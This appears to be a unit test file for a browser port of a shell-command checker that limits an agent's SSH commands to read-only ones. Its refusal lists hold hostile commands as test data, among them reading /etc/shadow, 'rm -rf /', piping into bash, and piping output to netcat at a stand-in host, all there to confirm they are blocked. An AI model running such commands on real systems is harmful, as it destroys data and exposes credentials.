import assert from "node:assert/strict";
import { test } from "node:test";
import { check, checkWith, compileRuleProfile } from "../src/lib/ssh-mcp-checker";

// Unit tests for the browser port of the Aegis SSH-MCP checker against
// the Go code (internal/command/command.go, internal/rules/engine.go)
// and the unmodified rules/readonly-safe.json from the product repo
// (PR #9 anchored-patterns branch — see src/rules/aegis-ssh-mcp/SOURCE.md).
//
// The matrix is the one in the design handoff
// (fleet-ops/handoffs/aegis-ssh-mcp-redesign-2026-12-31.md, change 2).

const allowed = [
  "uptime",
  "df -h",
  "systemctl status nginx",
  "ps aux | grep nginx",
  "cat /etc/hostname",
];

const refused = [
  "cat /etc/shadow",
  "cat /etc/hostname /etc/shadow",
  "env reboot",
  "env cat /etc/shadow",
  "hostname newname",
  "date -s 2020-01-01",
  "dmesg -C",
  "uptime && id",
  "uptime; id",
  "echo $(id)",
  "`uptime`",
  "uptime > /tmp/x",
  "ps aux | bash",
  "ps aux | grep x /etc/passwd",
  "rm -rf /",
  "cat '/etc/shadow",
  "   ",
];

for (const cmd of allowed) {
  test(`allowed: ${cmd}`, () => {
    const v = check(cmd);
    assert.equal(v.passed, true, `${cmd}: ${v.reason}`);
  });
}

for (const cmd of refused) {
  test(`refused: ${cmd}`, () => {
    const v = check(cmd);
    assert.equal(v.passed, false, `"${cmd}" unexpectedly allowed`);
  });
}

// The pipe filters: the sanctioned read-only filters pass, file
// operands and unknown filters do not (Go validatePipelineFilterSegment).
test("pipe filter whitelist", () => {
  for (const cmd of [
    "ps aux | grep nginx",
    "ps aux | head -n 5",
    "ps aux | tail",
    "ps aux | sort -r",
    "ps aux | uniq -c",
    "ps aux | wc -l",
    "ps aux | cut -d ' ' -f 1",
    "ps aux | tr a-z A-Z",
  ]) {
    assert.equal(check(cmd).passed, true, cmd);
  }
});

test("pipe filter refusals", () => {
  for (const cmd of [
    "ps aux | bash",
    "ps aux | grep x /etc/passwd",
    "ps aux | grep --color x",
    "ps aux | head /etc/passwd",
    "ps aux | sed s/a/b/",
    "ps aux | nc evil.example",
    "ps aux | tr",
    "ps aux | tr a b c",
  ]) {
    assert.equal(check(cmd).passed, false, `"${cmd}" unexpectedly allowed`);
  }
});

// The readonly-safe anchors (PR #9): bare env is allowed; env with any
// argument is not; multi-file cat out of the named set is not.
test("anchored patterns (rules at main 5d8f6b2)", () => {
  assert.equal(check("env").passed, true);
  assert.equal(check("printenv").passed, true);
  // ^printenv$ — printing a named variable is no longer allowed
  assert.equal(check("printenv PATH").passed, false);
  assert.equal(check("env reboot").passed, false);
  assert.equal(check("cat /etc/hostname /etc/shadow").passed, false);
  assert.equal(check("uptime extra-arg").passed, true); // ^uptime(\s+.*)?$
});

// bfd4050f: a command may not switch to another host (blacklist at main
// 94bac976) and systemctl's whitelist no longer accepts any operand.
test("host-switching systemctl is refused", () => {
  for (const cmd of [
    "systemctl status -H otherhost nginx",
    "systemctl status --host=otherhost nginx",
    "systemctl -M otherhost status nginx",
    "hostnamectl -H otherhost",
    "timedatectl --machine=otherhost",
  ]) {
    const v = check(cmd);
    assert.equal(v.passed, false, cmd);
  }
  assert.equal(check("systemctl status nginx").passed, true);
});

// Shell-operator refusal happens at parse time, before any rule.
test("operators are refused at parse time", () => {
  for (const cmd of ["uptime && id", "uptime; id", "uptime > /tmp/x", "echo $(id)", "`uptime`", "uptime |  "]) {
    const v = check(cmd);
    assert.equal(v.passed, false);
    assert.match(v.reason, /operator|substitution|pipe|unclosed|empty/i);
  }
});

// The custom profile shown on the page (docs/rules.md format, patterns
// anchored at both ends): a host where the agent may only run uptime,
// df -h and systemctl status nginx.
const customProfile = {
  profile_name: "webhost-readonly",
  executable_whitelist_regex: ["^uptime$", "^df$", "^systemctl$"],
  whitelist_regex: ["^uptime$", "^df\\s+-h$", "^systemctl\\s+status\\s+nginx$"],
};

test("the page's custom profile example decides as shown", () => {
  const rules = compileRuleProfile(customProfile);
  for (const cmd of ["uptime", "df -h", "systemctl status nginx"]) {
    assert.equal(checkWith(rules, cmd).passed, true, cmd);
  }
  for (const cmd of ["systemctl restart nginx", "df -h /root", "cat /etc/shadow"]) {
    assert.equal(checkWith(rules, cmd).passed, false, `"${cmd}" unexpectedly allowed`);
  }
});

// Whatever the patterns say, the parser refuses chaining, redirects and
// command substitution before any profile is consulted.
test("operators are refused even by a permissive profile", () => {
  const rules = compileRuleProfile({
    profile_name: "permissive",
    whitelist_regex: ["^.*$"],
  });
  for (const cmd of ["uptime && id", "uptime > /tmp/x", "echo $(id)"]) {
    assert.equal(checkWith(rules, cmd).passed, false, cmd);
  }
  assert.equal(checkWith(rules, "uptime").passed, true);
});
